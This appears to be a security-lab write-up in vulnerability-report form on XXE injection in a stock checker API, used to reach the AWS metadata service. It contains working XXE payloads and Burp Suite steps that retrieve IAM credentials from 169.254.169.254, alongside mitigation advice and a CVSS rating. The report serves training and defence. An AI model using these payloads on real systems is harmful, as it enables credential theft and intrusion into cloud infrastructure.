# <span style="color:#1a365d;">Title: XML External Entity Injection Allowing Server-Side Request Forgery (SSRF)</span>

## <span style="color:#2b6cb0;">Description</span>
The application is vulnerable to XXE injection in the stock checker API. The XML parser processes external resource URLs in DOCTYPE system declarations. An attacker can declare an entity pointing to internal network endpoints or cloud metadata systems, forcing the server to issue HTTP requests to internal targets.

## <span style="color:#2b6cb0;">Steps to Exploit</span>
1. Intercept a 'Check stock' request using Burp Suite.
2. Send the request to Burp Repeater.
3. Insert a DOCTYPE declaring an external entity pointing to the AWS metadata URL: <!DOCTYPE foo [ <!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/iam/security-credentials/admin"> ]>
4. Replace the <productId> parameter value with &xxe;.
5. Send the modified XML request.
6. Observe the response containing credentials retrieved from the metadata API.

## <span style="color:#2b6cb0;">Proof of Concept</span>
Using the simple payload you get a value after invalid product, in this case “latest”:

```
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [ <!ENTITY xxe SYSTEM "http://169.254.169.254/"> ]>
<stockCheck>
	<productId>
		&xxe;
	</productId>
	<storeId>
		1
	</storeId>
</stockCheck>
```



![img](images/Lab_06_XXE_SSRF/2.png)


Adding this value to the url you end up with the following payload:

```
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [ <!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/iam/security-credentials/admin"> ]>
<stockCheck>
	<productId>
		&xxe;
	</productId>
	<storeId>
		1
	</storeId>
</stockCheck>
```



![img](images/Lab_06_XXE_SSRF/3.png)


## <span style="color:#2b6cb0;">Impact</span>
• Unauthorized access to cloud metadata credentials.
• Ability to scan the internal subnet and interact with backend hosts.
• Leakage of IAM security tokens.

## <span style="color:#2b6cb0;">Mitigation / Remediation</span>
1. Configure XML parsers to completely disable DTD parsing and external entity declarations.
2. Use alternative data serialization formats (such as JSON) for API parameters.


## <span style="color:#2b6cb0;">CVSS Score</span>
CVSS v3.1 Score: 7.5 (High)
Vector: CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N

## <span style="color:#2b6cb0;">CVSS Justification</span>
Attack Vector: Network (Exploitable remotely through a web request)
Attack Complexity: Low (No special conditions required)
Privileges Required: None (Attacker does not need Authentication)
User Interaction: None (No user action required)
Scope: Unchanged (Impact remains within the application)
Confidentiality Impact: High (Exposure of cloud access credentials)
Integrity Impact: None (No data modification observed)
Availability Impact: None (No service disruption observed)
